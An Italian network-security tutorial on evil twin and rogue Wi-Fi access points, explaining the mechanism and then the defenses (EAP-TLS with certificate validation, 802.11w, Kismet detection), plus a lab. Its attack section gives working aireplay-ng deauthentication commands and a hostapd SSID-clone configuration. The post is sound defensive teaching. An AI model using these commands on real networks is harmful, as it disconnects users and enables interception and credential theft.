---
title: "Evil twin e rogue AP: attaccare e rilevare i falsi access point Wi-Fi"
description: "Come un access point clone con lo stesso SSID sottrae i client, perché la deauthentication funziona senza PMF, e come 802.11w, EAP-TLS con validazione del certificato e il WIDS ne riducono il rischio."
slug: "evil-twin-rogue-ap-detection"
date: 2026-12-04T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
    - Packet Analysis
keywords:
    - evil twin
    - rogue AP
    - deauthentication
    - 802.11w
    - PMF
    - WIDS
    - Kismet
image: "cover.png"
toc: true
math: true
links:
  - title: "RFC 5216 — The EAP-TLS Authentication Protocol"
    description: Autenticazione reciproca con certificati, la difesa che rende inutile un AP clone.
    website: https://www.rfc-editor.org/rfc/rfc5216
  - title: "hostapd — documentazione ufficiale"
    description: Il daemon per access point e authenticator 802.1X usato in laboratorio, con le opzioni ieee80211w.
    website: https://w1.fi/hostapd/
  - title: "Kismet — documentazione"
    description: Wireless sniffer e WIDS passivo per individuare AP non autorizzati e anomalie.
    website: https://www.kismetwireless.net/docs/
  - title: "Aircrack-ng — deauthentication"
    description: Descrizione ufficiale del frame di deauthentication e del suo uso in laboratorio.
    website: https://www.aircrack-ng.org/doku.php?id=deauthentication
---

## Perché conta

Nel Wi-Fi il client sceglie la rete leggendo un **nome**, l'SSID, e il segnale più forte tra gli AP che lo annunciano. Nessuna delle due cose dimostra chi sia davvero l'access point. Un laptop in una sala d'attesa che si riconnette a "CaffeCentrale" lo fa perché ha già salvato quel nome, non perché abbia verificato qualcosa.

Un **evil twin** sfrutta questo: un AP controllato dall'attaccante, con lo stesso SSID (e spesso lo stesso BSSID), un segnale più alto e magari un captive portal che chiede la password. Un **rogue AP** è un caso diverso ma affine: un AP non autorizzato collegato alla rete aziendale, per esempio un router portato da un dipendente, che apre una porta laterale verso la LAN. Entrambi aggirano il perimetro cablato che abbiamo costruito con [802.1X e NAC]({{< relref "post/nac-8021x" >}}) e [WPA3]({{< relref "post/wpa3-wifi-security" >}}).

## Come funziona

Un client in roaming sceglie tra più AP con lo stesso SSID in base all'RSSI. Con un modello di path loss logaritmico la potenza ricevuta a distanza $d$ è

$$P_r(d) = P_0 - 10\,n\,\log_{10}\!\left(\frac{d}{d_0}\right)$$

dove $P_0$ è la potenza a $d_0 = 1\,\text{m}$ e $n$ l'esponente di attenuazione (2 in spazio libero, 3–4 al chiuso). Se l'attaccante trasmette a $+10\,\text{dB}$ rispetto all'AP legittimo, a parità di distanza vince sempre. In più, i frame di gestione 802.11 (deauthentication, disassociation) sono in chiaro e **non autenticati** senza 802.11w: chiunque può forgiarli con il MAC dell'AP.

```mermaid
sequenceDiagram
    participant C as Client
    participant L as AP legittimo (ch 6)
    participant E as Evil twin (ch 11)
    C->>L: Associato, traffico normale
    E-->>C: Deauth forgiata (src = BSSID di L)
    C->>C: Perde la connessione, scansiona
    C->>E: Probe request / Association (SSID uguale, RSSI più alto)
    E-->>C: Association response
    C->>E: Traffico, DHCP, DNS, HTTP
    Note over E: L'attaccante fa da gateway e vede/modifica il traffico
```

## L'attacco

In laboratorio (rete e dispositivi propri, mai su reti altrui) l'attaccante usa una scheda in monitor mode per forgiare le deauth e `hostapd` per il clone.

```bash
# 1. monitor mode e ricognizione
sudo ip link set wlan1 down && sudo iw wlan1 set monitor control
sudo ip link set wlan1 up
sudo airodump-ng wlan1                    # trova SSID, BSSID, canale

# 2. deauth mirata verso un client (laboratorio)
sudo aireplay-ng --deauth 10 -a AA:BB:CC:00:11:22 -c DE:AD:BE:EF:00:01 wlan1

# 3. clone su un altro canale
cat > evil.conf <<'CONF'
interface=wlan2
ssid=CaffeCentrale
channel=11
hw_mode=g
wpa=2
wpa_passphrase=password-qualsiasi
CONF
sudo hostapd evil.conf
```

Con una rete **WPA2-Personal** il clone non conosce la PSK vera, ma può comunque catturare l'handshake parziale (messaggi 1 e 2 del 4-way handshake) per l'attacco offline. Con una rete **aperta** o con captive portal il client trasmette senza alcuna protezione. Il vero punto debole sono le reti **WPA2/WPA3-Enterprise** in cui il client non valida il certificato del RADIUS: accetta qualunque server e consegna le credenziali al clone (PEAP/MSCHAPv2 craccabile).

## La difesa

Tre livelli, dal più efficace al più debole.

**1. Autenticazione reciproca.** Con EAP-TLS ([RFC 5216](https://www.rfc-editor.org/rfc/rfc5216)) il client verifica il certificato del server e il server quello del client: un AP clone, che non parla con il RADIUS vero, non può completare l'handshake. Sul client (esempio `wpa_supplicant`) la validazione deve essere **obbligatoria**:

```ini {hl_lines=[6,7,8]}
network={
    ssid="CorpWiFi"
    key_mgmt=WPA-EAP
    eap=TLS
    identity="laptop-042"
    ca_cert="/etc/ssl/corp-radius-ca.pem"
    domain_suffix_match="radius.corp.example"
    client_cert="/etc/ssl/laptop-042.pem"
    private_key="/etc/ssl/laptop-042.key"
    ieee80211w=2
}
```

**2. Protected Management Frames (802.11w).** Con `ieee80211w=2` (obbligatorio) le deauth e disassociation sono autenticate: i frame forgiati vengono scartati. Sul lato AP:

```ini {hl_lines=[6,7]}
interface=wlan0
ssid=CorpWiFi
wpa=2
rsn_pairwise=CCMP
wpa_key_mgmt=WPA-EAP-SHA256
ieee80211w=2
group_mgmt_cipher=AES-128-CMAC
ieee8021x=1
auth_server_addr=10.0.0.10
auth_server_port=1812
auth_server_shared_secret=CAMBIAMI
```

**3. Rilevamento (WIDS).** Un sensore passivo come Kismet segnala SSID aziendali visti con BSSID non in whitelist, o stesso BSSID con canale e vendor diversi, e picchi di deauth:

```bash
kismet -c wlan1
# alert tipici: DEAUTHFLOOD, BSSTIMESTAMP, APSPOOF
```

Contro i rogue AP cablati serve anche la porta: 802.1X sulle porte di accesso, port security e un inventario di AP autorizzati confrontato con ciò che i sensori vedono.

## Lab

Con due schede Wi-Fi USB e un client di test (tutti tuoi), configura `hostapd` come AP "CorpWiFi" con `ieee80211w=0`, poi avvia un secondo AP con lo stesso SSID.

1. Forgia una deauth con `aireplay-ng`: il client si riconnette al clone?
2. Riconfigura entrambi con `ieee80211w=2` e ripeti.
3. Con Kismet attivo, quale alert compare e perché?

{{< rawhtml >}}
<details><summary>Soluzione</summary>

<p><strong>1.</strong> Con PMF disabilitato la deauth forgiata viene accettata: il client scansiona e si associa all'AP con RSSI più alto, cioè il clone (verificabile con <code>iw dev wlan0 link</code> e dal BSSID mostrato).</p>
<p><strong>2.</strong> Con <code>ieee80211w=2</code> il client scarta le deauth prive di MIC valido: resta associato all'AP legittimo. Resta possibile un clone <em>non</em> basato su deauth, ma con EAP-TLS e <code>ca_cert</code> fissato il client rifiuta comunque il certificato del falso RADIUS.</p>
<p><strong>3.</strong> Kismet segnala <code>APSPOOF</code> (SSID noto visto con BSSID/canale non attesi) e, nel passo 1, <code>DEAUTHFLOOD</code>. Il confronto con la whitelist è ciò che distingue un clone da un AP legittimo sullo stesso SSID.</p>

</details>
{{< /rawhtml >}}

## Conclusione

Il Wi-Fi si fida del nome e del segnale: per questo un AP clone funziona. Le difese vere sono la verifica dell'identità del server (EAP-TLS con CA fissata), l'autenticazione dei frame di gestione (802.11w) e un sensore che confronti ciò che è nell'aria con ciò che è autorizzato. Nessuna da sola basta, insieme chiudono la porta.

**Prossimo nella serie:** [TLS inspection]({{< relref "post/tls-inspection-forward-proxy" >}}) · [Torna alla roadmap]({{< relref "post/network-security-roadmap" >}})
